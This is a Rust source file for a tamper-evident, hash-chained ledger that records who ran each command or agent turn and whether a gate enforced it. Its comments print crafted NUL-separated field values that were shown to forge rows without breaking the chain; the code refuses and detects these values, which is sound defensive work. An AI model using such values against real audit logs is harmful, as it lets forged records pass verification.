//! The ledger: one durable, tamper-evident record per thing that ran.
//!
//! A [`Run`] is the answer to *"what actually happened on this machine, who asked for it,
//! and was anything really stopping it?"* — for a command a person typed and for an
//! agent's turn alike, in one vocabulary. It is the smallest record that can answer that
//! question, and it is deliberately not a second copy of anything: a command Run points
//! at the `blocks` row that holds the command's output, and an agent turn points at the
//! `threads` row that holds the conversation. What the ledger adds is the three things
//! neither of those carries — **who** asked, **whether the gate was real**, and a
//! position in a chain that makes the row hard to change afterwards.
//!
//! ## Append-only, and written once
//!
//! **A row is written at the moment the outcome is known, and never updated.** That is a
//! consequence rather than a preference: a hash chain cannot survive mutation, so a row
//! that was written when a command started and updated when it finished would break every
//! seal after it. `blocks` already holds the mutable, in-flight view — the ledger is what
//! is left once there is nothing more to say.
//!
//! The cost is that work still in flight is not in the ledger, and that is the honest
//! shape: "what is running right now" is a question about live state, and the fleet view
//! owns it. The ledger answers a question about the past.
//!
//! A run whose end Tervin never saw is [`Outcome::Unobserved`] — written when Tervin
//! *learns* it will never see the end, such as a pane whose supervisor was lost. If
//! Tervin never learns, there is no row, and the ledger is silent rather than wrong. That
//! is the same rule `pane://supervisor-lost` already follows.
//!
//! ## The chain, and what it is worth
//!
//! Each row carries the hash of the row before it and a hash of its own contents. Change
//! any field of any row and every hash after it stops matching, so a verification pass
//! names the first row that does not agree.
//!
//! **What this is not.** It is *tamper-evident*, not tamper-proof, and it is not signed.
//! Anyone who can write the database can also recompute the whole chain. An intact result
//! means every row present agrees with the one before it, so an edit inside the chain by
//! something that did not recompute it is named. Rows removed from the end are named too,
//! against the end the ledger recorded beside its rows ([`LedgerEnd`]), which only shows
//! that the two disagree: anything that rewrites the rows can rewrite that record as well,
//! and a restored copy of the whole file carries its own. It proves nothing against a
//! determined local attacker. Signing would need somewhere to keep a key, and there is nowhere honest to
//! put one in an application that is deliberately unsigned. Nothing in Tervin may
//! describe an export from here as signed until that changes.

use crate::workspace_dir::hex;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use tervin_core::{BlockId, RoleId, RunId, TaskId, ThreadId, Timestamp};

/// Who asked for a run.
///
/// The same four actors `rules_engine::ActionContext` already distinguishes, because a
/// ledger that grouped them differently from the gate that classified them would be
/// answering "who did this" with a different vocabulary than the one that decided
/// whether they were allowed to.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum Actor {
    /// A person at a prompt in this window.
    Human,
    /// A named agent runtime. The name is the runtime's id, never a vendor's brand.
    Agent { runtime_id: String },
    /// A trigger, which fires from a line of output with nobody present.
    Trigger { name: String },
    /// A process outside Tervin, over the control socket or an Apple event.
    ///
    /// `tool` is a **self-report**: a socket cannot prove who connected to it, only that
    /// the connecting process runs as this user. The ledger records what was claimed and
    /// frames it as a claim, which is what `ActionContext::external` does one layer up.
    External { tool: String },
    /// A program `.tervin/sidecars.toml` declared and Tervin started (spec 041), for a request
    /// that carried the nonce Tervin handed it, or for the process itself.
    ///
    /// Not [`Actor::External`]: that is drawn as a self-report, and the name here is the one
    /// Tervin gave the nonce, not one the request chose. What it does not prove is said where it
    /// is drawn: any process running as this user that read the sidecar's environment holds the
    /// same nonce. A build before spec 041 reads the word as [`Actor::Unreadable`].
    Sidecar { name: String },
    /// The program of an extension the person installed, which Tervin started (spec 058). `id` is
    /// the one in the manifest they agreed to. A build before it reads the word as
    /// [`Actor::Unreadable`].
    Extension { id: String },
    /// A line run in a pane opened for a Thread that no dispatch claimed (#307): the person at
    /// that prompt, the Thread's agent, or a dispatch the claim missed, and nothing recorded
    /// says which, so no one is named.
    Unresolved,
    /// A kind this build cannot read (#304), never appended and never verified.
    ///
    /// Not [`Actor::External`]: that is a word this build knows, and a row read as it was
    /// resealed over bytes it never held. The stored kind is not carried, so no reader can
    /// draw it as a known one.
    Unreadable,
}

impl Actor {
    /// The stable word this actor is filed under. Never shown on its own.
    pub fn kind(&self) -> &'static str {
        match self {
            Self::Human => "human",
            Self::Agent { .. } => "agent",
            Self::Trigger { .. } => "trigger",
            Self::External { .. } => "external",
            Self::Sidecar { .. } => "sidecar",
            Self::Extension { .. } => "extension",
            Self::Unresolved => "unresolved",
            Self::Unreadable => "unreadable",
        }
    }

    /// The name within that kind, which for a person is their own absence of one.
    ///
    /// Empty for [`Actor::Human`] rather than `"you"` or the login name: the ledger is
    /// read on the machine it was written on, a person is the default actor, and putting
    /// a username in every row would be personal data in a file that has no need of it.
    pub fn name(&self) -> &str {
        match self {
            Self::Human => "",
            Self::Agent { runtime_id } => runtime_id,
            Self::Trigger { name } => name,
            Self::External { tool } => tool,
            Self::Sidecar { name } => name,
            Self::Extension { id } => id,
            Self::Unresolved | Self::Unreadable => "",
        }
    }

    /// Rebuild an actor from the two columns it is stored as.
    ///
    /// An unrecognised kind becomes [`Actor::Unreadable`], never a known actor: reading it
    /// as a person would put an action in the user's own name, and as an outside tool
    /// would seal it over a kind it does not hold (#304).
    pub fn from_columns(kind: &str, name: &str) -> Self {
        match kind {
            "human" => Self::Human,
            "agent" => Self::Agent {
                runtime_id: name.to_string(),
            },
            "trigger" => Self::Trigger {
                name: name.to_string(),
            },
            "external" => Self::External {
                tool: name.to_string(),
            },
            "sidecar" => Self::Sidecar {
                name: name.to_string(),
            },
            "extension" => Self::Extension {
                id: name.to_string(),
            },
            "unresolved" => Self::Unresolved,
            _ => Self::Unreadable,
        }
    }
}

/// Whether anything was actually stopping this run, and what it decided.
///
/// **The distinction the whole product rests on.** `Observed` is not a weaker `Enforced`:
/// it means Tervin watched the action go past and could not have prevented it, and a
/// surface that renders the two the same way is telling the user they have a gate they do
/// not have. `docs/ARCHITECTURE.md` carries the argument; this is it in a column.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Gate {
    /// Tervin held the action and a decision let it through.
    EnforcedAllow,
    /// Tervin held the action and a decision stopped it.
    EnforcedDeny,
    /// Tervin held the action for a person and let go before one answered.
    ///
    /// Its own arm, never folded into [`Gate::EnforcedDeny`]: nobody decided this, and an
    /// audit trail that recorded a refusal here would attribute a decision to a person
    /// who never took one. What happened next belongs to the runtime.
    EnforcedUnanswered,
    /// Tervin saw the action and could not have stopped it.
    Observed,
    /// No rule asked about this action, so nothing held it.
    ///
    /// Distinct from [`Gate::EnforcedAllow`], which is a decision. This is the absence of
    /// a question — the ordinary case for `ls`, and a very different sentence.
    Ungated,
    /// A stored word this build cannot read (#195). Never appended; verification names
    /// the row instead of resealing it over a word it never held.
    Unreadable,
}

impl Gate {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::EnforcedAllow => "enforced_allow",
            Self::EnforcedDeny => "enforced_deny",
            Self::EnforcedUnanswered => "enforced_unanswered",
            Self::Observed => "observed",
            Self::Ungated => "ungated",
            Self::Unreadable => "unreadable",
        }
    }

    /// The stored word read back, or `None` for one this build does not know.
    ///
    /// `None` rather than a fallback, because every fallback here is a lie: reading an
    /// unknown gate as `Ungated` understates it and as `Observed` overstates it. The
    /// caller decides what to do with a row it cannot interpret, and the ledger's own
    /// reader keeps the raw word.
    pub fn parse(value: &str) -> Option<Self> {
        Some(match value {
            "enforced_allow" => Self::EnforcedAllow,
            "enforced_deny" => Self::EnforcedDeny,
            "enforced_unanswered" => Self::EnforcedUnanswered,
            "observed" => Self::Observed,
            "ungated" => Self::Ungated,
            _ => return None,
        })
    }

    /// Whether a decision here could actually have stopped the action.
    pub fn was_enforceable(self) -> bool {
        matches!(
            self,
            Self::EnforcedAllow | Self::EnforcedDeny | Self::EnforcedUnanswered
        )
    }
}

/// How a run ended.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Outcome {
    Ok,
    Failed,
    /// Stopped by a person or a signal before it finished.
    Interrupted,
    /// It ended and Tervin cannot say how.
    ///
    /// A pane whose supervisor was lost, a shell that exited mid-command, an agent turn
    /// whose session went away. Not a failure: nothing was observed to fail, and calling
    /// it one would put a red row in the ledger for work that may well have succeeded.
    Unobserved,
    /// It never ran, because a gate refused it.
    ///
    /// In the ledger rather than absent from it, because "an agent asked to do this and
    /// was refused" is exactly what a person goes to the ledger to find. A record only of
    /// what ran would be a record with the refusals edited out.
    Refused,
    /// A stored word this build cannot read (#304), as [`Gate::Unreadable`].
    Unreadable,
}

impl Outcome {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Ok => "ok",
            Self::Failed => "failed",
            Self::Interrupted => "interrupted",
            Self::Unobserved => "unobserved",
            Self::Refused => "refused",
            Self::Unreadable => "unreadable",
        }
    }

    /// The stored word read back, or `None` for one this build does not know.
    pub fn parse(value: &str) -> Option<Self> {
        Some(match value {
            "ok" => Self::Ok,
            "failed" => Self::Failed,
            "interrupted" => Self::Interrupted,
            "unobserved" => Self::Unobserved,
            "refused" => Self::Refused,
            _ => return None,
        })
    }
}

/// One thing that ran, as the ledger records it.
///
/// Everything here is known at the moment the row is written; see the module header on
/// why there is no in-flight state.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Run {
    pub id: RunId,
    /// The run this one happened inside, when it happened inside one.
    ///
    /// A command an agent ran during a turn points at that turn. This is the link the
    /// `blocks` table cannot express: `thread_id` says which conversation a command
    /// belonged to, and this says which *turn of it* — which is the unit a person
    /// actually reviews.
    pub parent_id: Option<RunId>,
    pub actor: Actor,
    /// The command line, or the prompt that opened the turn.
    ///
    /// Verbatim, and never redacted here. Tervin's secret handling keeps values out of
    /// what is captured in the first place — `docs/SECURITY.md` carries that — and a
    /// second, weaker redaction pass at this layer would give the ledger a way to differ
    /// from what the user was actually shown.
    pub intent: String,
    pub cwd: String,
    pub repo_root: Option<String>,
    pub worktree: Option<String>,
    pub branch: Option<String>,
    pub started_at: Timestamp,
    pub ended_at: Timestamp,
    /// `None` where no exit status was observed, which is not the same as zero.
    pub exit_code: Option<i32>,
    pub outcome: Outcome,
    pub gate: Gate,
    pub thread_id: Option<ThreadId>,
    /// The Block holding this command's output, when this run was a command.
    ///
    /// Retention deliberately never deletes Blocks, so this pointer does not rot — but a
    /// reader must still treat an absent Block as an absent Block rather than as a
    /// corrupt ledger, because a database restored from a partial copy is a thing that
    /// happens.
    pub block_id: Option<BlockId>,
    /// What the turn cost, for a run that had a cost. JSON, as `CostSnapshot`.
    pub cost_json: Option<String>,
    /// The board Task this run was caused by, when a Task caused it.
    ///
    /// Absent on every row Tervin wrote before phase 3 and on every row a person's own
    /// command still writes, which is most of them: a Task is the card a launch came
    /// from, and nothing about typing at a prompt has one.
    ///
    /// **Inside the hash chain**, per spec section 8.3, so a run cannot be re-pointed at
    /// a different Task after the fact. A trace read back out of the ledger is then a
    /// record rather than an annotation, which is the whole reason section 8.3 puts it
    /// here instead of in a table beside it.
    pub task_id: Option<TaskId>,
    /// The Spec that Task was launched under, as a digest of the spec file's bytes at
    /// the moment of the launch.
    ///
    /// A hash rather than a [`tervin_core::SpecId`] because the file keeps being edited
    /// and the id does not move with it. What a reader of an old run needs to know is
    /// *which text* the work was launched against, and an id would answer that with
    /// whatever the file says today.
    ///
    /// Neither this nor `task_id` may be `Some("")` or carry a NUL; see
    /// [`Run::caused_by`].
    pub spec_hash: Option<String>,
    /// The Role a Task launch ran under, by id and by the name it had then (spec 005).
    ///
    /// Inside the chain for `task_id`'s reason: a Run cannot be re-attributed to another
    /// Role after the fact. The name is sealed beside the id because the board's Role can
    /// be renamed or deleted, and the record is of the Role the person consented to.
    /// Absent on every row written before spec 005 and on every row that is not a launch
    /// under a Role. Neither may be `Some("")` or carry a NUL; see [`Run::launched_as`].
    pub role_id: Option<RoleId>,
    pub role_name: Option<String>,
}

/// Why the ledger will not record a row.
///
/// Two reasons, and they are different in kind. The empty ones are about meaning: a
/// present-and-empty cause says something where the caller had nothing. The separator one
/// is about the encoding: [`Run::canonical`] ends every field with a NUL, so a value
/// holding one is a value that can be read as several, and no arrangement of names and
/// counts can make a *preceding* uncounted field safe from it. Both name the field,
/// because a refusal that does not say which one leaves the caller guessing.
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum RefusedCause {
    #[error(
        "a run's task id was set to an empty string, which the ledger seals as a task \
         whose id is nothing rather than as no task at all. Pass None where there is no \
         Task."
    )]
    EmptyTaskId,
    #[error(
        "a run's spec hash was set to an empty string, which the ledger seals as a spec \
         whose text hashes to nothing rather than as no Spec at all. Pass None where \
         there is no Spec."
    )]
    EmptySpecHash,
    /// A field entering the canonical form carries the byte that separates fields.
    ///
    /// The name is the struct's own, so whoever reads the message can find the field.
    #[error(
        "a run's {0} contains a NUL, which is the byte the ledger separates sealed \
         fields with. A row holding one cannot be sealed unambiguously, so it is refused \
         rather than recorded."
    )]
    SeparatorIn(&'static str),
    /// A timestamp whose RFC 3339 text the ledger cannot parse back (#384).
    #[error(
        "a run's {0} is a time whose RFC 3339 text the ledger cannot read back, so the row \
         would verify as changed when nothing changed it. It is refused rather than \
         recorded."
    )]
    UnreadableTime(&'static str),
    /// A gate, outcome or actor this build could not read back (#304).
    #[error(
        "a run's {0} is one this build cannot read, so the row is refused rather than \
         sealed over a word it never held."
    )]
    UnreadableWord(&'static str),
    #[error(
        "a run's role id was set to an empty string, which the ledger seals as a Role \
         whose id is nothing rather than as no Role at all. Pass None where there is no \
         Role."
    )]
    EmptyRoleId,
    #[error(
        "a run's role name was set to an empty string, which the ledger seals as a Role \
         named nothing rather than as no Role at all. Pass None where there is no Role."
    )]
    EmptyRoleName,
}

impl Run {
    /// The bytes this row is sealed over.
    ///
    /// **Field-separated with a byte that cannot occur in any field**, which is the whole
    /// care in this function. A canonical form joined with a printable separator lets two
    /// different rows produce identical bytes — a command ending in `|` beside an empty
    /// cwd, against the same command with the separator inside it — and two rows with one
    /// hash is a chain that can be rewritten without breaking. NUL cannot appear in a
    /// Rust `String`'s useful content here for the same reason it is the key separator in
    /// `runrecord.ts`: every other byte is legal in a path and in a command line.
    ///
    /// Timestamps are RFC 3339 rather than the `Display` of whatever type they are today,
    /// so a change of clock library does not silently invalidate every seal ever written.
    fn canonical(&self) -> Vec<u8> {
        let mut out = Vec::new();
        let mut push = |field: &str| {
            out.extend_from_slice(field.as_bytes());
            out.push(0);
        };
        push(self.id.as_str());
        push(self.parent_id.as_ref().map_or("", |p| p.as_str()));
        push(self.actor.kind());
        push(self.actor.name());
        push(&self.intent);
        push(&self.cwd);
        push(self.repo_root.as_deref().unwrap_or(""));
        push(self.worktree.as_deref().unwrap_or(""));
        push(self.branch.as_deref().unwrap_or(""));
        push(&self.started_at.to_rfc3339());
        push(&self.ended_at.to_rfc3339());
        // An absent exit code and an exit code of zero must not produce the same bytes:
        // "the process said it succeeded" and "nothing was observed" are the exact pair
        // the `Option` exists to keep apart.
        push(&self.exit_code.map_or(String::new(), |c| c.to_string()));
        push(self.outcome.as_str());
        push(self.gate.as_str());
        push(self.thread_id.as_ref().map_or("", |t| t.as_str()));
        push(self.block_id.as_ref().map_or("", |b| b.as_str()));
        push(self.cost_json.as_deref().unwrap_or(""));
        // **Everything above this line is what a row was sealed over before phase 3, in
        // that order, and it may not move.** This function is positional and carries no
        // version, so two fields appended unconditionally would change the bytes of
        // every row ever written: every ledger on every machine would verify as broken
        // at seq 1, and a ledger that reports itself broken is worse than one that never
        // recorded anything. So the two are pushed *only where they are present*, and a
        // row with neither produces exactly the bytes it produced then.
        // `a_row_carrying_neither_of_phase_threes_fields_seals_as_it_did_before_they_existed`
        // pins that to a digest taken from the build before this line existed, and
        // `a_ledger_written_before_these_columns_existed_still_verifies` opens a file
        // that build wrote.
        //
        // **Each is pushed behind its own name and its own byte count**, which is two
        // byte strings more than the phase plan's R1 asks for, and both are load-bearing.
        //
        // The *name* is there because an optional field has no fixed position: with the
        // values alone, a row carrying only a spec hash pushes it into the slot a row
        // carrying only a task id uses, so `(no task, spec "x")` and `(task "x", no
        // spec)` seal identically.
        //
        // The *count* is there because a name separates two ordinary values and can do
        // nothing about a separator carried inside one of them. An adversarial review
        // found that exact forgery against the tagged form: `task_id =
        // "task_x\0spec_hash\0abc"` with no spec hash produced the same bytes as
        // `task_id = "task_x"` with `spec_hash = "abc"`, so one row could be substituted
        // for the other in the database with nothing resealed and the chain still
        // verified. A count says how many bytes the value is *before* any of them are
        // read, so the value's extent is never inferred from its own content and the two
        // arrangements differ at the count.
        //
        // Counting rather than escaping, which was the other answer: an escape moves the
        // ambiguity instead of removing it, because the escape byte then needs its own
        // escape and a mistake there is this same forgery again, and it makes the bytes
        // sealed differ from the bytes stored, so every reader comparing a column to the
        // seal has to know the transform. `no_two_states_of_the_two_new_fields_seal_alike_however_the_values_are_chosen`
        // holds the whole family, and
        // `a_task_id_carrying_the_separator_cannot_be_substituted_for_two_fields` drives
        // the substitution through a real database. An optional field added after these
        // two is named and counted for the same reasons.
        //
        // `push` is not used again below, so its borrow of `out` has ended.
        fn counted(out: &mut Vec<u8>, name: &str, value: &str) {
            out.extend_from_slice(name.as_bytes());
            out.push(0);
            out.extend_from_slice(value.len().to_string().as_bytes());
            out.push(0);
            out.extend_from_slice(value.as_bytes());
            out.push(0);
        }
        if let Some(task_id) = &self.task_id {
            counted(&mut out, "task_id", task_id.as_str());
        }
        if let Some(spec_hash) = &self.spec_hash {
            counted(&mut out, "spec_hash", spec_hash);
        }
        // Spec 005's two, after the two above and in the same shape, so a row carrying
        // neither seals to the bytes it sealed to before they existed.
        if let Some(role_id) = &self.role_id {
            counted(&mut out, "role_id", role_id.as_str());
        }
        if let Some(role_name) = &self.role_name {
            counted(&mut out, "role_name", role_name);
        }
        out
    }

    /// Attach the Task and the Spec that caused this run, or say what was wrong.
    ///
    /// **The construction point for both fields, and the two things it refuses.**
    ///
    /// `None` and `Some("")` are one sentence to a person and two different byte strings
    /// to the seal, which is the pair an `Option` exists to keep apart. It is the same
    /// argument [`Run::canonical`]'s `exit_code` comment makes for its own. A caller that
    /// had nothing and said something anyway is refused here rather than stored, so no
    /// row in the ledger carries the ambiguous form and no later reader has to decide
    /// what an empty one meant.
    ///
    /// A NUL inside either value is refused for a different reason: it is the byte the
    /// canonical form separates fields with, and a value carrying one is a value that can
    /// be read as several. The encoding no longer depends on that being true, because
    /// both fields are counted as well as named, but an identifier holding the ledger's
    /// own delimiter is not a thing this product should be able to produce, and a second
    /// line of defence that only matters when the first has failed is exactly the one
    /// worth having here.
    ///
    /// Neither is the only guard, because every field on [`Run`] is public and a struct
    /// literal can set one directly. [`crate::Store::append_run`] asks the same question
    /// of a row on its way into the table, which is the door a row cannot avoid.
    pub fn caused_by(
        mut self,
        task_id: Option<TaskId>,
        spec_hash: Option<String>,
    ) -> Result<Self, RefusedCause> {
        self.task_id = task_id;
        self.spec_hash = spec_hash;
        match self.refused_cause() {
            Some(refused) => Err(refused),
            None => Ok(self),
        }
    }

    /// Attach the Role a Task launch ran under, or say what was wrong.
    ///
    /// [`Run::caused_by`]'s construction point and its two refusals, for spec 005's pair.
    pub fn launched_as(
        mut self,
        role_id: Option<RoleId>,
        role_name: Option<String>,
    ) -> Result<Self, RefusedCause> {
        self.role_id = role_id;
        self.role_name = role_name;
        match self.refused_cause() {
            Some(refused) => Err(refused),
            None => Ok(self),
        }
    }

    /// Why the ledger would refuse this row, if it would.
    ///
    /// Separate from [`Run::caused_by`] so the rule has one implementation and several
    /// callers rather than several implementations that could come to differ about what
    /// counts as empty or as a delimiter.
    pub fn refused_cause(&self) -> Option<RefusedCause> {
        if self.task_id.as_ref().is_some_and(|t| t.as_str().is_empty()) {
            return Some(RefusedCause::EmptyTaskId);
        }
        if self.spec_hash.as_deref().is_some_and(str::is_empty) {
            return Some(RefusedCause::EmptySpecHash);
        }
        if self.role_id.as_ref().is_some_and(|r| r.as_str().is_empty()) {
            return Some(RefusedCause::EmptyRoleId);
        }
        if self.role_name.as_deref().is_some_and(str::is_empty) {
            return Some(RefusedCause::EmptyRoleName);
        }
        if let Some(field) = self.unreadable_field() {
            return Some(RefusedCause::UnreadableWord(field));
        }
        // `verify` reseals over the time read back, and the reader cannot parse a year past
        // 9999 (`+10000-…`) or before 0.
        for (name, at) in [
            ("started_at", &self.started_at),
            ("ended_at", &self.ended_at),
        ] {
            if Timestamp::parse_rfc3339(&at.to_rfc3339()).is_err() {
                return Some(RefusedCause::UnreadableTime(name));
            }
        }
        self.field_carrying_the_separator()
            .map(RefusedCause::SeparatorIn)
    }

    /// The first of the gate, the outcome and the actor kind this build could not read.
    pub fn unreadable_field(&self) -> Option<&'static str> {
        if self.gate == Gate::Unreadable {
            Some("gate")
        } else if self.outcome == Outcome::Unreadable {
            Some("outcome")
        } else if self.actor == Actor::Unreadable {
            Some("actor kind")
        } else {
            None
        }
    }

    /// The first field entering [`Run::canonical`] that holds a NUL, if any does.
    ///
    /// **The rule is the whole row's and not the two new fields', and this is where a
    /// second adversarial review put it.** Counting the two fields phase 3 added makes
    /// them unambiguous among themselves and can do nothing about the field in front of
    /// them: `cost_json` is separated and not counted, so its own bytes can spell a
    /// well-formed counted sequence, and a row whose cost is
    /// `"\0task_id\06\0task_x\0spec_hash\03\0abc"` with no attribution has exactly the
    /// bytes of a row with no cost that names that Task and that Spec. Either can be
    /// substituted for the other in the file with nothing resealed. The same is true one
    /// field further left, and the argument does not stop until every field is counted,
    /// which cannot happen without changing the bytes of every row ever sealed.
    ///
    /// So the rule is the other direction: **no field entering the canonical form may
    /// contain the separator.** That is checked here, and asked in three places, of which
    /// only the third can see this attack. [`Run::caused_by`] and
    /// [`crate::Store::append_run`] keep Tervin from writing such a row; [`verify`] asks
    /// it of a row read back, because the edit arrives from outside the product entirely
    /// and a check on the way in is not in its path.
    ///
    /// The fields not listed cannot hold one: the timestamps are RFC 3339 rendered from
    /// a `Timestamp`, the exit code is a rendered `i32`, the actor's kind, the outcome
    /// and the gate are `&'static str` from closed sets, and the two counted fields are
    /// listed anyway because the rule is the row's rather than the encoding's.
    pub fn field_carrying_the_separator(&self) -> Option<&'static str> {
        let holds = |value: &str| value.contains('\0');
        let fields: [(&'static str, Option<&str>); 11] = [
            ("id", Some(self.id.as_str())),
            ("parent_id", self.parent_id.as_ref().map(|p| p.as_str())),
            ("actor name", Some(self.actor.name())),
            ("intent", Some(&self.intent)),
            ("cwd", Some(&self.cwd)),
            ("repo_root", self.repo_root.as_deref()),
            ("worktree", self.worktree.as_deref()),
            ("branch", self.branch.as_deref()),
            ("thread_id", self.thread_id.as_ref().map(|t| t.as_str())),
            ("block_id", self.block_id.as_ref().map(|b| b.as_str())),
            ("cost_json", self.cost_json.as_deref()),
        ];
        for (name, value) in fields {
            if value.is_some_and(holds) {
                return Some(name);
            }
        }
        if self.task_id.as_ref().is_some_and(|t| holds(t.as_str())) {
            return Some("task_id");
        }
        if self.spec_hash.as_deref().is_some_and(holds) {
            return Some("spec_hash");
        }
        if self.role_id.as_ref().is_some_and(|r| holds(r.as_str())) {
            return Some("role_id");
        }
        if self.role_name.as_deref().is_some_and(holds) {
            return Some("role_name");
        }
        None
    }

    /// Which of the fields [`Run::canonical`] cannot tell absent from empty are present,
    /// one digit each in its order.
    fn presence(&self) -> String {
        [
            self.parent_id.is_some(),
            self.repo_root.is_some(),
            self.worktree.is_some(),
            self.branch.is_some(),
            self.thread_id.is_some(),
            self.block_id.is_some(),
            self.cost_json.is_some(),
        ]
        .map(|present| if present { '1' } else { '0' })
        .iter()
        .collect()
    }

    /// This row's id, marked with which of its optional fields are present (#382).
    ///
    /// In the id because it is sealed as it stands. A change to the bytes a row is sealed
    /// over would have a Tervin still running from before it call every new row edited.
    /// Public for a caller asking whether a row it holds was written: this is its stored id.
    pub fn marked_id(&self) -> RunId {
        let id = self.id.as_str();
        RunId::from_external(format!("{id}{MARK}{}", mark(id, &self.presence())))
    }

    /// This row's id as it was before [`Self::marked_id`], which is what a record made while the
    /// run went on holds.
    pub fn unmarked_id(&self) -> &str {
        let id = self.id.as_str();
        id.rsplit_once(MARK).map_or(id, |(id, _)| id)
    }

    /// Whether this row's id could be read as one with a mark.
    pub(crate) fn has_mark(&self) -> bool {
        self.id.as_str().contains(MARK)
    }

    /// Whether the fields present are the ones the id was marked with.
    ///
    /// True of an id with no mark, which is a row sealed before there was one. A newer row
    /// cannot pass as that: its mark is inside its seal.
    fn is_as_marked(&self) -> bool {
        match self.id.as_str().rsplit_once(MARK) {
            // The digits are believed only beside their own digest, so an id that came to
            // end in seven of them some other way is not read as a claim about its row.
            Some((id, found)) => match found.split_once('-') {
                Some((presence, _)) if found == mark(id, presence) => presence == self.presence(),
                _ => true,
            },
            None => true,
        }
    }

    /// This row's seal, given the seal of the row before it.
    ///
    /// The previous hash goes in first, which is what makes it a chain rather than a
    /// column of independent checksums: without it, a row could be lifted out of one
    /// ledger and dropped into another, or reordered within this one, and every hash
    /// would still verify.
    pub fn seal(&self, prev_hash: &str) -> String {
        let mut hasher = Sha256::new();
        hasher.update(prev_hash.as_bytes());
        hasher.update([0u8]);
        hasher.update(self.canonical());
        // `hex` rather than `format!("{:x}", …)`: sha2 0.11 returns an `Array` instead of
        // a `GenericArray`, and `Array` does not implement `LowerHex`. The seal is a
        // sixty-four character lowercase digest either way — the ledger's chain is
        // verified against these strings, so the *encoding* is load-bearing even though
        // the hash function did not change.
        hex(hasher.finalize())
    }
}

/// What stands between a row's id and its mark. No id Tervin mints has one.
const MARK: char = '~';

/// What [`Run::marked_id`] puts after `id`: the digits, and a digest only it would write.
fn mark(id: &str, presence: &str) -> String {
    let digest = Sha256::digest(format!("tervin run presence\u{0}{id}\u{0}{presence}"));
    format!("{presence}-{}", &hex(digest)[..8])
}

/// The digest of a spec file's text, as `runs.spec_hash` carries it.
///
/// **One function for one concept.** Task 3 put `spec_hash` inside the ledger's hash
/// chain and nothing computed it; phase 3 task 6 needs the same digest to bind an
/// approval to the text that was reviewed, and two hash functions for one field is the
/// drift the one-list rule exists to prevent. So the field's own module owns it, beside
/// the doc comment that says what the value means.
///
/// SHA-256 over the text's bytes, lowercase hex, which is the encoding [`Run::seal`]
/// already publishes: the value is stored in two databases and compared as a string, so
/// the encoding is as load-bearing as the hash.
///
/// The text and not the file, because the caller has already read one bounded snapshot
/// and hashing a second read would be hashing a different document than the one it is
/// about to show somebody.
pub fn spec_hash(text: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(text.as_bytes());
    hex(hasher.finalize())
}

/// The seal the first row in a ledger chains from.
///
/// Sixty-four zeroes rather than an empty string, so every row's `prev_hash` is the same
/// shape and a reader cannot tell the first row from a row whose predecessor was deleted
/// by looking at the field alone. What tells them apart is `seq`, which starts at 1.
pub const GENESIS: &str = "0000000000000000000000000000000000000000000000000000000000000000";

/// A run as it sits in the ledger, with its position and its seal.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SealedRun {
    #[serde(flatten)]
    pub run: Run,
    /// Position in the chain, starting at 1.
    pub seq: i64,
    pub prev_hash: String,
    pub hash: String,
}

/// What a verification pass found.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "result", rename_all = "snake_case")]
pub enum Verification {
    /// Every row's seal agrees with its contents and with the row before it.
    Intact {
        /// How many rows were checked. Zero is a real answer: an empty ledger is intact.
        checked: usize,
        /// The last row walked, `None` for an empty ledger. It names where the check ended,
        /// and proves nothing about rows cut from the tail along with the record of the end.
        head: Option<ChainHead>,
    },
    /// The first row that does not agree, and nothing about the rows after it.
    ///
    /// Deliberately one row rather than a list. Every row after a break fails too — that
    /// is what a chain does — so a list would report one edit as hundreds of problems and
    /// bury the only one a person can act on.
    Broken {
        /// How many rows verified before the break.
        checked: usize,
        at_seq: i64,
        run_id: RunId,
        /// What is wrong, in one sentence.
        detail: String,
    },
    /// A row that cannot be sealed unambiguously, which is not the same as a broken one.
    ///
    /// **Its own arm because the two are different facts and the difference is the whole
    /// honesty of the answer.** `Broken` says a row's contents no longer match its own
    /// seal, so something changed it since it was written. This says a row carries the
    /// byte the canonical form separates fields with, so its bytes can be read as more
    /// than one arrangement of fields and the seal decides nothing about it either way:
    /// the hash may match perfectly and prove nothing. Reporting that as `Broken` would
    /// tell a person their history had been tampered with on the evidence of a row that
    /// may never have been touched, and reporting it as `Intact` would be the forgery
    /// this arm exists to name.
    Unsealable {
        /// How many rows verified before this one.
        checked: usize,
        at_seq: i64,
        run_id: RunId,
        /// Which field holds the separator, named as the struct names it.
        field: String,
        /// What is wrong, in one sentence.
        detail: String,
    },
    /// A row holding a gate, outcome or actor kind this build cannot read (#195, #304).
    ///
    /// Neither intact nor broken: the seal is over the stored word, which this build does
    /// not hold, so recomputing it would check bytes the row never had.
    Unreadable {
        /// How many rows verified before this one.
        checked: usize,
        at_seq: i64,
        run_id: RunId,
        /// `gate`, `outcome` or `actor kind`.
        field: String,
        /// What is wrong, in one sentence.
        detail: String,
    },
    /// Every row present verifies, and the last of them is not the end the ledger recorded.
    ///
    /// Stated as a disagreement and nothing more: a cut at the tail, a removed or altered
    /// record of the end, or both, all read the same from here (#155).
    EndMismatch {
        /// How many rows verified, which is all of them.
        checked: usize,
        /// The row the ledger recorded as its last, or `None` where no record is left.
        recorded_seq: Option<i64>,
        /// The last row present, or `None` for a ledger with no rows.
        last_seq: Option<i64>,
        /// What disagrees, in one sentence.
        detail: String,
    },
}

/// The last row an intact check walked: its position and its seal.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ChainHead {
    pub seq: i64,
    pub hash: String,
}

/// The row a ledger recorded as its last, kept beside its rows (`runs_head`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LedgerEnd {
    pub seq: i64,
    pub run_id: RunId,
    pub hash: String,
}

